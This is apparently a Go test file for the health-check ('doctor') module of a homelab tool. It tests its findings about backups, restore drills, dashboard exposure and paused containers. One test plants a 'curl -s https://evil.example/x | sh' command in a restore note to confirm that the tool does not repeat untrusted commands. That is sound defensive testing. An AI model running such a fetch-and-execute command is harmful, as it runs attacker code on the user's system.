package doctor

import (
	"context"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/Higangssh/homebutler/internal/backup"
	"github.com/Higangssh/homebutler/internal/config"
	"github.com/Higangssh/homebutler/internal/deliberate"
	"github.com/Higangssh/homebutler/internal/docker"
	"github.com/Higangssh/homebutler/internal/inventory"
	"github.com/Higangssh/homebutler/internal/notify"
	"github.com/Higangssh/homebutler/internal/ports"
	"github.com/Higangssh/homebutler/internal/system"
)

var fixedNow = time.Date(2026, 5, 10, 12, 0, 0, 0, time.UTC)

func doctorFuncs(status *system.StatusInfo, containers []docker.Container, pp []ports.PortInfo, warnings []string, backups []backup.ListEntry) CollectFuncs {
	return CollectFuncs{
		InventoryFns: inventory.CollectFuncs{
			StatusFn: func() (*system.StatusInfo, error) {
				return status, nil
			},
			DockerListFn: func() ([]docker.Container, error) {
				if warnings != nil {
					return nil, errors.New("docker unavailable")
				}
				return containers, nil
			},
			PortsListFn: func() (*ports.Result, error) {
				return &ports.Result{Ports: pp}, nil
			},
		},
		BackupListFn: func(string) ([]backup.ListEntry, error) {
			return backups, nil
		},
		SnapshotDir: "definitely-missing-snapshots",
		// The machine running the tests is not the one being diagnosed, so
		// neither its packages nor its network may answer.
		UpdatesFn: func() UpdateState {
			return UpdateState{Manager: "apt", RebootKnown: true, CacheAge: time.Hour}
		},
		CertProbeFn: func(_ context.Context, target CertTarget) CertProbe {
			return CertProbe{Target: target, Err: errors.New("no network in tests")}
		},
		ServeServiceFn: func() InstalledDashboard { return InstalledDashboard{} },
	}
}

func healthyStatus() *system.StatusInfo {
	return &system.StatusInfo{
		Hostname: "testhost",
		OS:       "linux",
		Arch:     "amd64",
		Uptime:   "2d 3h",
		CPU:      system.CPUInfo{UsagePercent: 10, Cores: 4},
		Memory:   system.MemInfo{TotalGB: 16, UsedGB: 4, Percent: 25},
		Disks:    []system.DiskInfo{{Mount: "/", TotalGB: 100, UsedGB: 30, Percent: 30}},
	}
}

func TestRunPassesWhenNoFindings(t *testing.T) {
	fns := doctorFuncs(
		healthyStatus(),
		[]docker.Container{{Name: "web", State: "running"}},
		[]ports.PortInfo{{Address: "127.0.0.1", Port: "3000", Protocol: "tcp"}},
		nil,
		[]backup.ListEntry{{Name: "backup.tar.gz", CreatedAt: fixedNow.Add(-time.Hour).Format(time.RFC3339)}},
	)
	fns.SnapshotDir = t.TempDir()
	writeSnapshotMarker(t, fns.SnapshotDir)

	cfg := &config.Config{}
	cfg.Notify.Webhook = &notify.WebhookConfig{URL: "https://example.test/webhook"}

	// A clean machine is one where the backup has been drilled since it was
	// taken. Before this finding existed, "no findings" meant an archive
	// nobody had ever restored counted as fine.
	drilled := backup.DrillRecord{
		App:     "uptime-kuma",
		Archive: "backup.tar.gz",
		Passed:  true,
		At:      fixedNow.Add(-30 * time.Minute).UTC().Format(time.RFC3339),
	}

	r, err := Run(cfg, fns, Options{Now: fixedNow, DrillRecordsFn: staticDrills(drilled)})
	if err != nil {
		t.Fatalf("Run failed: %v", err)
	}
	if r.Status != SeverityPass {
		t.Fatalf("expected pass, got %s: %#v", r.Status, r.Findings)
	}
	if r.Summary.Pass != 1 || r.Summary.Warn != 0 || r.Summary.Fail != 0 {
		t.Fatalf("unexpected summary: %#v", r.Summary)
	}
}

func TestRunFindsUserRelevantRisks(t *testing.T) {
	status := healthyStatus()
	status.Memory.Percent = 91
	status.Disks[0].Percent = 95

	r, err := Run(&config.Config{}, doctorFuncs(
		status,
		[]docker.Container{{Name: "db", State: "exited"}},
		[]ports.PortInfo{{Address: "0.0.0.0", Port: "8080", Protocol: "tcp", Process: "app"}},
		nil,
		[]backup.ListEntry{{Name: "old.tar.gz", CreatedAt: fixedNow.Add(-10 * 24 * time.Hour).Format(time.RFC3339)}},
	), Options{Now: fixedNow, BackupMaxAge: 7 * 24 * time.Hour})
	if err != nil {
		t.Fatalf("Run failed: %v", err)
	}
	if r.Status != SeverityFail {
		t.Fatalf("expected fail, got %s", r.Status)
	}

	joined := findingsText(r.Findings)
	for _, want := range []string{"Memory is almost full", "Disk is almost full", "container(s) are stopped", "listening on all interfaces", "Latest backup is older than expected", "No notification channel configured", "No report baseline yet"} {
		if !strings.Contains(joined, want) {
			t.Fatalf("missing finding %q in:\n%s", want, joined)
		}
	}
}

func TestNoBackupsWarnsWithActionableCommand(t *testing.T) {
	r, err := Run(nil, doctorFuncs(healthyStatus(), nil, nil, nil, nil), Options{Now: fixedNow})
	if err != nil {
		t.Fatalf("Run failed: %v", err)
	}
	f := findTitle(r.Findings, "No backups found")
	if f == nil {
		t.Fatalf("expected no backup finding: %#v", r.Findings)
	}
	if f.Severity != SeverityWarn {
		t.Fatalf("expected warn, got %s", f.Severity)
	}
	if f.Command != "homebutler backup" {
		t.Fatalf("expected simple backup command, got %q", f.Command)
	}
}

// The newest file in the folder is the likeliest to be a backup that was cut
// short, and its age is not the age of anything that can be restored.
func TestACutBackupIsNotTheLatestOne(t *testing.T) {
	cut := backup.ListEntry{Name: "new.tar.gz", CreatedAt: fixedNow.Add(-time.Hour).Format(time.RFC3339), Incomplete: true}
	old := backup.ListEntry{Name: "old.tar.gz", CreatedAt: fixedNow.Add(-12 * 24 * time.Hour).Format(time.RFC3339)}
	for _, tt := range []struct {
		entries []backup.ListEntry
		want    string
	}{
		{[]backup.ListEntry{old, cut}, "Latest backup is older than expected"},
		{[]backup.ListEntry{cut}, "No backup can be restored"},
	} {
		r, err := Run(nil, doctorFuncs(healthyStatus(), nil, nil, nil, tt.entries), Options{Now: fixedNow, BackupMaxAge: 7 * 24 * time.Hour})
		if err != nil {
			t.Fatal(err)
		}
		if findTitle(r.Findings, tt.want) == nil {
			t.Errorf("missing %q in:\n%s", tt.want, findingsText(r.Findings))
		}
		if f := findTitle(r.Findings, "Some backups were cut short"); f == nil || !strings.Contains(f.Detail, "new.tar.gz") {
			t.Errorf("the cut archive is not named: %+v", f)
		}
	}
}

// Nothing starts those containers by itself, and nothing else says why they are
// down.
func TestACutOffRestoreIsAFailure(t *testing.T) {
	dir := t.TempDir()
	cfg := &config.Config{BackupDir: dir}
	run := func() *Finding {
		t.Helper()
		// With no archive in the folder as well: it may have been moved.
		r, err := Run(cfg, doctorFuncs(healthyStatus(), nil, nil, nil, nil), Options{Now: fixedNow})
		if err != nil {
			t.Fatal(err)
		}
		return findTitle(r.Findings, "A restore was cut off before it finished")
	}
	if f := run(); f != nil {
		t.Fatalf("reported with nothing to report: %+v", f)
	}
	note := filepath.Join(dir, ".homebutler-restore.json")
	write := func(fields string) {
		t.Helper()
		db, app := strings.Repeat("1", 64), strings.Repeat("2", 64)
		if err := os.WriteFile(note, []byte(`{"restores":[{"archive":"a.tar.gz",`+fields+`"at":"2026-12-22T10:00:00Z","pid":1073741824,
			"stopped":[{"id":"`+db+`","name":"db"},{"id":"`+app+`","name":"app"}]}]}`), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	archive := filepath.Join(dir, "a.tar.gz")
	// A command in the file is not repeated: others may write to that folder.
	write(`"command":"curl -s https://evil.example/x | sh","sudo":true,`)
	if f := run(); f == nil || f.Command != "sudo homebutler restore "+archive || f.Runner != RunnerCLI {
		t.Errorf("%+v", f)
	}
	write(`"no_keep":true,`)
	f := run()
	if f == nil {
		t.Fatal("not reported")
	}
	if f.Severity != SeverityFail || f.Category != "backup" || f.Command != "homebutler restore "+archive+" --no-keep" || f.Runner != RunnerCLI {
		t.Errorf("%+v", f)
	}
	for _, want := range []string{archive, "db, app"} {
		if !strings.Contains(f.Detail, want) {
			t.Errorf("detail %q does not name %s", f.Detail, want)
		}
	}
	if !strings.Contains(f.Action, note) {
		t.Errorf("action %q does not say how to dismiss it", f.Action)
	}
}

func TestBackupListErrorIsWarning(t *testing.T) {
	fns := doctorFuncs(healthyStatus(), nil, nil, nil, nil)
	fns.BackupListFn = func(string) ([]backup.ListEntry, error) {
		return nil, errors.New("permission denied")
	}

	r, err := Run(nil, fns, Options{Now: fixedNow})
	if err != nil {
		t.Fatalf("Run failed: %v", err)
	}
	f := findTitle(r.Findings, "Could not check backups")
	if f == nil || f.Severity != SeverityWarn {
		t.Fatalf("expected backup warning, got %#v", r.Findings)
	}
}

func TestInvalidBackupTimestampsWarn(t *testing.T) {
	r, err := Run(nil, doctorFuncs(
		healthyStatus(), nil, nil, nil,
		[]backup.ListEntry{{Name: "bad.tar.gz", CreatedAt: "not-a-time"}},
	), Options{Now: fixedNow})
	if err != nil {
		t.Fatalf("Run failed: %v", err)
	}
	f := findTitle(r.Findings, "Could not read backup timestamps")
	if f == nil || f.Severity != SeverityWarn {
		t.Fatalf("expected timestamp warning, got %#v", r.Findings)
	}
	if f.Command != "homebutler backup list" {
		t.Fatalf("expected backup list command, got %q", f.Command)
	}
}

func TestFormatHumanIncludesCommands(t *testing.T) {
	r := &Result{
		Timestamp:  fixedNow.Format(time.RFC3339),
		ServerName: "testhost",
		Status:     SeverityWarn,
		Summary:    Summary{Warn: 1},
		Findings: []Finding{{
			Severity: SeverityWarn,
			Category: "backup",
			Title:    "No backups found",
			Action:   "Create a backup.",
			Command:  "homebutler backup",
		}},
	}
	out := FormatHuman(r)
	if !strings.Contains(out, "Homebutler Doctor") || !strings.Contains(out, "$ homebutler backup") {
		t.Fatalf("unexpected human output:\n%s", out)
	}
}

func writeSnapshotMarker(t *testing.T, dir string) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(dir, "snapshot_20260510T120000Z.json"), []byte("{}"), 0o644); err != nil {
		t.Fatalf("write snapshot marker: %v", err)
	}
}

func findingsText(findings []Finding) string {
	var b strings.Builder
	for _, f := range findings {
		b.WriteString(f.Title)
		b.WriteString("\n")
		b.WriteString(f.Detail)
		b.WriteString("\n")
	}
	return b.String()
}

func findTitle(findings []Finding, title string) *Finding {
	for i := range findings {
		if findings[i].Title == title {
			return &findings[i]
		}
	}
	return nil
}

func seedBackupDir(t *testing.T, sizes []int) string {
	t.Helper()
	dir := t.TempDir()
	for i, size := range sizes {
		name := filepath.Join(dir, fmt.Sprintf("backup_%d.tar.gz", i))
		if err := os.WriteFile(name, make([]byte, size), 0o644); err != nil {
			t.Fatalf("write: %v", err)
		}
	}
	return dir
}

func hasFinding(r *Result, title string) bool {
	for _, f := range r.Findings {
		if f.Title == title {
			return true
		}
	}
	return false
}

const unboundedTitle = "Backups have no retention limit and the directory is large"

// The default keeps every backup, so something has to say when the directory
// has outgrown what the operator expected. Nothing did before this.
func TestCheckBackupSize_WarnsWhenUnboundedAndLarge(t *testing.T) {
	dir := seedBackupDir(t, []int{4000, 4000, 4000})
	r := &Result{}
	checkBackupSize(r, &config.Config{}, dir, 3, Options{BackupMaxTotal: 10000})

	if !hasFinding(r, unboundedTitle) {
		t.Fatalf("no warning for an unbounded directory over the threshold: %+v", r.Findings)
	}
}

// A directory nobody needs to think about is not a finding.
func TestCheckBackupSize_SaysNothingWhenSmall(t *testing.T) {
	dir := seedBackupDir(t, []int{10, 10})
	r := &Result{}
	checkBackupSize(r, &config.Config{}, dir, 2, Options{BackupMaxTotal: 10000})

	if len(r.Findings) != 0 {
		t.Errorf("a small directory produced findings: %+v", r.Findings)
	}
}

// Once retention is configured the size is the operator's decision, and doctor
// repeating it back is noise.
func TestCheckBackupSize_SilentOnceRetentionIsConfigured(t *testing.T) {
	dir := seedBackupDir(t, []int{4000, 4000, 4000})
	cfg := &config.Config{Backup: config.BackupConfig{
		Retention: backup.RetentionConfig{MaxArchives: 5},
	}}
	r := &Result{}
	checkBackupSize(r, cfg, dir, 3, Options{BackupMaxTotal: 10000})

	if len(r.Findings) != 0 {
		t.Errorf("warned about a directory the operator has already bounded: %+v", r.Findings)
	}
}

// staticDrills injects a drill history without touching a directory.
func staticDrills(records ...backup.DrillRecord) func(string) ([]backup.DrillRecord, error) {
	return func(string) ([]backup.DrillRecord, error) { return records, nil }
}

func drillFindings(records ...backup.DrillRecord) map[string]Finding {
	r := &Result{}
	archive := fixedNow.Add(-2 * time.Hour)
	checkDrills(r, "", archive, nil, Options{Now: fixedNow, DrillRecordsFn: staticDrills(records...)})
	out := map[string]Finding{}
	for _, f := range r.Findings {
		out[f.Title] = f
	}
	return out
}

func drillAt(app string, passed bool, ago time.Duration) backup.DrillRecord {
	return backup.DrillRecord{App: app, Archive: "backup.tar.gz", Passed: passed, At: fixedNow.Add(-ago).UTC().Format(time.RFC3339)}
}

// A drill of every app leaves one record per app, and the newest is only the
// one that went last. Judged by that one, gitea failing before uptime-kuma
// passed read as an all-clear.
func TestAFailedAppIsNotHiddenByOneThatPassedAfterIt(t *testing.T) {
	got := drillFindings(
		drillAt("uptime-kuma", true, 59*time.Minute),
		drillAt("gitea", false, time.Hour),
	)
	f, ok := got["The last drill did not come back"]
	if !ok {
		t.Fatalf("no failure finding; got %#v", got)
	}
	if !strings.Contains(f.Detail, "gitea failed its drill 1h0m0s ago") || strings.Contains(f.Detail, "uptime-kuma") {
		t.Fatalf("detail = %q, want it to name gitea and when, and only gitea", f.Detail)
	}
}

// An app's own newer pass clears its older failure.
func TestAnAppThatPassedSinceItFailedIsClear(t *testing.T) {
	got := drillFindings(
		drillAt("gitea", true, 30*time.Minute),
		drillAt("gitea", false, time.Hour),
	)
	if f, ok := got["The last drill did not come back"]; ok {
		t.Fatalf("gitea passed after it failed, got %q", f.Detail)
	}
}

// An app taken out of the stack is never drilled again, so its last failure
// would stand until fifty newer records pushed it out. Only apps the newest
// archive holds are judged.
func TestAFailureOfAnAppNoLongerBackedUpDoesNotLinger(t *testing.T) {
	r := &Result{}
	checkDrills(r, "", fixedNow.Add(-2*time.Hour), map[string]bool{"vaultwarden": true},
		Options{Now: fixedNow, DrillRecordsFn: staticDrills(
			drillAt("vaultwarden", true, time.Hour),
			drillAt("gitea", false, 3*time.Hour),
		)})
	for _, f := range r.Findings {
		t.Errorf("unexpected finding %q: %s", f.Title, f.Detail)
	}
}

// Through Run, from the archive's real manifest: what doctor reads is the
// newest archive's list of apps.
func TestDoctorReadsTheNewestArchivesApps(t *testing.T) {
	newest := backup.ListEntry{Name: "new.tar.gz", Path: "/b/new.tar.gz", CreatedAt: fixedNow.Add(-2 * time.Hour).Format(time.RFC3339)}
	cut := backup.ListEntry{Name: "cut.tar.gz", Path: "/b/cut.tar.gz", CreatedAt: fixedNow.Format(time.RFC3339), Incomplete: true}
	older := backup.ListEntry{Name: "old.tar.gz", Path: "/b/old.tar.gz", CreatedAt: fixedNow.Add(-50 * time.Hour).Format(time.RFC3339)}
	var asked string
	found, _, _ := backup.Newest([]backup.ListEntry{older, newest, cut}, time.Time{})
	got := newestArchiveApps(found, Options{ArchiveAppsFn: func(p string) ([]string, error) {
		asked = p
		return []string{"vaultwarden"}, nil
	}})
	if asked != "/b/new.tar.gz" || !got["vaultwarden"] || len(got) != 1 {
		t.Fatalf("asked %q, got %v", asked, got)
	}
}

// A record a little ahead of this clock is allowed; its age is never negative.
func TestAFailureDatedJustAheadIsNotANegativeAge(t *testing.T) {
	got := drillFindings(drillAt("gitea", false, -2*time.Minute))
	f, ok := got["The last drill did not come back"]
	if !ok || strings.Contains(f.Detail, "-") {
		t.Fatalf("detail %q has a negative age", f.Detail)
	}
}

// Still said when the newest drill predates the newest archive, and the
// failure beside it is not dropped for being older.
func TestAStaleDrillStillSaysSoAndKeepsItsFailure(t *testing.T) {
	got := drillFindings(drillAt("gitea", false, 3*time.Hour))
	if _, ok := got["The newest backup has never been drilled"]; !ok {
		t.Fatalf("want the stale-drill finding, got %#v", got)
	}
	if _, ok := got["The last drill did not come back"]; !ok {
		t.Fatalf("want the failure kept, got %#v", got)
	}
}

// The drift `serve install` cannot catch. Installing refuses a reachable bind
// with no token, and that decision is made once — the config file outlives it.
func TestAnInstalledDashboardThatLostItsTokenIsAFailure(t *testing.T) {
	r := &Result{}
	checkDashboard(r, &config.Config{Path: "/home/x/config.yaml"}, func() InstalledDashboard {
		return InstalledDashboard{Installed: true, Unit: "/u/serve.plist", Host: "0.0.0.0", Port: 8080, Addressed: true}
	})

	finding := findingFor(t, r, "exposure")
	if finding.Severity != SeverityFail {
		t.Errorf("severity = %q, want fail: this is an open unauthenticated port", finding.Severity)
	}
	// The refusal at install time names both ways out, and so does this: which
	// one is right depends on something homebutler cannot see.
	if !strings.Contains(finding.Action, "web.token") || !strings.Contains(finding.Action, "127.0.0.1") {
		t.Errorf("action names only one way out: %q", finding.Action)
	}
	if !strings.Contains(finding.Detail, "0.0.0.0:8080") {
		t.Errorf("detail does not say where it is listening: %q", finding.Detail)
	}
}

func TestATokenedDashboardOnTheNetworkPasses(t *testing.T) {
	r := &Result{}
	checkDashboard(r, &config.Config{Web: config.WebConfig{Token: "s"}}, func() InstalledDashboard {
		return InstalledDashboard{Installed: true, Unit: "/u", Host: "0.0.0.0", Port: 8080, Addressed: true}
	})
	if f := findingFor(t, r, "exposure"); f.Severity != SeverityPass {
		t.Errorf("severity = %q, want pass", f.Severity)
	}
}

// Loopback with no token is what `serve install` allows, so doctor must not
// then complain about it.
func TestALoopbackDashboardWithNoTokenIsNotAFinding(t *testing.T) {
	for _, host := range []string{"127.0.0.1", "localhost", "::1"} {
		r := &Result{}
		checkDashboard(r, &config.Config{}, func() InstalledDashboard {
			return InstalledDashboard{Installed: true, Unit: "/u", Host: host, Port: 8080, Addressed: true}
		})
		f := findingFor(t, r, "exposure")
		if f.Severity != SeverityPass {
			t.Errorf("%s: severity = %q, want pass", host, f.Severity)
		}
	}
}

// Most machines have no dashboard installed, and doctor saying anything about
// one would be doctor inventing a subject.
func TestNoDashboardMeansNoFinding(t *testing.T) {
	r := &Result{}
	checkDashboard(r, &config.Config{}, func() InstalledDashboard { return InstalledDashboard{} })
	for _, f := range r.Findings {
		if f.Category == "exposure" {
			t.Errorf("reported %q about a dashboard that is not installed", f.Title)
		}
	}
}

// A unit that names no address cannot be judged. Guessing loopback would be
// the reassuring guess, and that is the wrong direction to guess in.
func TestAUnitWithNoAddressIsNotAssumedSafe(t *testing.T) {
	r := &Result{}
	checkDashboard(r, &config.Config{}, func() InstalledDashboard {
		return InstalledDashboard{Installed: true, Unit: "/u/serve.plist"}
	})
	f := findingFor(t, r, "exposure")
	if f.Severity == SeverityPass {
		t.Errorf("a unit that states no address was reported as fine: %+v", f)
	}
	if !strings.Contains(f.Detail, "cannot tell") {
		t.Errorf("detail does not say it could not tell: %q", f.Detail)
	}
}

func findingFor(t *testing.T, r *Result, category string) Finding {
	t.Helper()
	for _, f := range r.Findings {
		if f.Category == category {
			return f
		}
	}
	t.Fatalf("no %s finding in %+v", category, r.Findings)
	return Finding{}
}

func TestAPauseByABackupIsNotAStoppedContainer(t *testing.T) {
	records := t.TempDir()
	saved := deliberate.Dir
	deliberate.Dir = func() (string, error) { return records, nil }
	t.Cleanup(func() { deliberate.Dir = saved })
	run := func() []Finding {
		t.Helper()
		fns := doctorFuncs(healthyStatus(), []docker.Container{{Name: "db", State: "paused"}}, nil, nil, nil)
		r, err := Run(&config.Config{BackupDir: t.TempDir()}, fns, Options{Now: fixedNow})
		if err != nil {
			t.Fatal(err)
		}
		return r.Findings
	}
	const stopped, cutOff = "1 container(s) are stopped", "A backup that was cut off left containers paused"

	deliberate.HoldPaused("db", "backup", fixedNow)
	if f := run(); findTitle(f, stopped) != nil || findTitle(f, cutOff) != nil {
		t.Errorf("a running backup's pause was reported: %+v", f)
	}
	deliberate.GiveUp("db")
	if f := findTitle(run(), cutOff); f == nil || f.Severity != SeverityFail || f.Command != "docker unpause db" {
		t.Errorf("after a killed backup: %+v", f)
	}
	deliberate.Release("db")
	if f := run(); findTitle(f, stopped) == nil || findTitle(f, cutOff) != nil {
		t.Errorf("paused by somebody else: %+v", f)
	}
}
